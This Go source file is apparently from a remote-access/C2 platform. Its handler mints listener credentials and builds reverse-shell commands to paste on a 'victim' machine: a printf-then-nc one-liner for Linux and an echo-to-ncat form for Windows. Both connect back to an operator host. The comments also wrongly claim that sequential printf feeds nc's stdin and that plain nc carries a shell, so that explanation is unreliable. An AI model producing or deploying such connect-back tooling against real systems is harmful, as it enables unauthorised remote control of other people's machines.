package api

import (
	"context"
	"strconv"
	"strings"
	"time"

	"github.com/gin-gonic/gin"
	"google.golang.org/grpc/codes"
	"google.golang.org/grpc/status"

	"xuantong/pkg/model"
	pb "xuantong/sdk/proto"
	"xuantong/sdk/workersdk"
)

// NcCredential 申请一条反弹接入凭据。
//
// 凭据由 nc 节点铸发：master 只转发调用与结果，**不持有凭据的生成材料**，
// 也不落库。返回给操作员的凭据只在这次响应里出现一次。
//
// 入参：
//   - worker：nc 节点名（留空取默认节点）
//   - listen_port：目标反弹端口（必须是该节点已配置的端口）
//   - host：受害端要连的地址主机部分（留空则由节点的公开地址推导）
//   - os：受害端系统（linux / windows），决定反弹命令模板
//   - subject：用途标签（可选）
//
// 返回凭据、到期时间与可直接粘贴到受害端执行的反弹命令。
func (h *Handler) NcCredential(c *gin.Context) {
	// 权限自检：路由层有 PermGuard，但 handler 自身也要独立把关——
	// 凭据是节点的全部接入权凭据，绝不能因为某个调用路径漏挂中间件而被拿到。
	if !h.requirePerm(c, PermHostOp) {
		return
	}
	var params struct {
		Worker     string `json:"worker"`
		ListenPort int    `json:"listen_port"`
		Host       string `json:"host"`
		OS         string `json:"os"`
		Subject    string `json:"subject"`
	}
	c.ShouldBindJSON(&params)
	if params.ListenPort <= 0 {
		failJSON(c, 400, "参数错误！")
		return
	}
	w, ok := h.ncWorker(c, params.Worker)
	if !ok {
		return
	}

	ctx, cancel := context.WithTimeout(context.Background(), 10*time.Second)
	defer cancel()
	var rsp *pb.CreateNcCredentialRsp
	err := h.Registry.CallNcOptional(ctx, w.Name, func(client pb.NcWorkerServiceClient) error {
		var callErr error
		rsp, callErr = client.CreateAccessCredential(ctx, &pb.CreateNcCredentialReq{
			ListenPort: int32(params.ListenPort),
			Subject:    params.Subject,
		})
		return callErr
	})
	if err != nil {
		if status.Code(err) == codes.Unimplemented {
			// 旧节点不支持接入鉴权：明确提示，不静默失败。
			// CallNcOptional 保证此时不写台账离线原因、不改节点在线状态。
			msg := "该节点未升级、不支持接入鉴权，请升级 nc 节点后重试"
			h.auditNc(c, model.AuditActionNcCredential, w.Name,
				"申请 NC 反弹接入凭据失败（节点 "+w.Name+"）："+msg, false, msg)
			failJSON(c, 400, msg)
			return
		}
		msg := "NC 监听器节点不可用：" + err.Error()
		h.auditNc(c, model.AuditActionNcCredential, w.Name,
			"申请 NC 反弹接入凭据失败（节点 "+w.Name+"）："+err.Error(), false, err.Error())
		failJSON(c, 500, msg)
		return
	}
	if rsp == nil || !rsp.GetOk() {
		msg := "NC 节点拒绝铸发接入凭据"
		if rsp != nil && rsp.GetMessage() != "" {
			msg = rsp.GetMessage()
		}
		h.auditNc(c, model.AuditActionNcCredential, w.Name,
			"申请 NC 反弹接入凭据失败（节点 "+w.Name+"）："+msg, false, msg)
		failJSON(c, 400, msg)
		return
	}
	if rsp.GetCredential() == "" {
		msg := "NC 节点返回的接入凭据为空"
		h.auditNc(c, model.AuditActionNcCredential, w.Name,
			"申请 NC 反弹接入凭据失败（节点 "+w.Name+"）："+msg, false, msg)
		failJSON(c, 500, msg)
		return
	}

	host := strings.TrimSpace(params.Host)
	if host == "" {
		host = ncShellHostOf(w)
	}
	command := buildNcReverseCommand(host, params.ListenPort, rsp.GetCredential(), params.OS)

	// 日志只记节点与端口，凭据本体绝不入执行日志与系统日志。
	h.auditNc(c, model.AuditActionNcCredential, w.Name,
		"为 NC 节点 "+w.Name+" 的反弹端口 "+strconv.Itoa(params.ListenPort)+" 铸发接入凭据",
		true, "")

	c.JSON(200, gin.H{
		"code":    200,
		"message": "接入凭据已铸发",
		"data": gin.H{
			"worker":      w.Name,
			"listen_port": params.ListenPort,
			"host":        host,
			"credential":  rsp.GetCredential(),
			"expires":     rsp.GetExpires(),
			"command":     command,
		},
	})
}

// ncShellHostOf 从节点的公开地址推导反弹端口的对外主机部分。
//
// nc 节点的 public_addr 是操作员终端数据面的地址（如 1.2.3.4:27005），
// 反弹端口与它在同一台机器上（部署配置里的多个 shell_ports），
// 因此取其主机部分即是对外可达的反弹地址。
//
// 推导不出时返回空串——调用方据此让操作员自己填，不要猜一个错的地址。
func ncShellHostOf(w *model.Worker) string {
	meta := workersdk.ParseNcMeta(w.MetaJSON)
	addr := strings.TrimSpace(meta.PublicAddr)
	if addr == "" {
		return ""
	}
	host, _ := splitHostPort(addr)
	return strings.TrimSpace(host)
}

// buildNcReverseCommand 生成可直接粘贴到受害端执行的反弹命令。
//
// 凭据必须作为**首行**发出：节点在登记主机前读首行校验，读走即剥离——
// 因此凭据既不进操作员终端的回显，也不进节点日志。
//
// Linux 形态：`printf 'XVB1 <token>\n'; nc <host> <port>`
//
//	printf 先把凭据行写进 nc 的 stdin，nc 随后接管同一个 stdin/stdout
//	承载 shell。必须用 `;` 顺序执行而不是管道——管道会让 nc 的 stdin
//	变成管道而拿不到终端输入。
//
// Windows 形态：`cmd /c "echo XVB1 <token>| ncat <host> <port>"`
//
//	Windows 没有 printf；用 echo 写入管道，ncat 接管。
//
// 主机部分为空时只给出凭据行，由操作员自行补齐地址。
func buildNcReverseCommand(host string, port int, credential, osType string) string {
	firstLine := "XVB1 " + credential
	if host == "" {
		return firstLine
	}
	target := host + ":" + strconv.Itoa(port)
	switch strings.ToLower(strings.TrimSpace(osType)) {
	case "windows":
		return `cmd /c "echo ` + firstLine + `| ncat ` + target + `"`
	default:
		return `printf '` + firstLine + `\n'; nc ` + target
	}
}
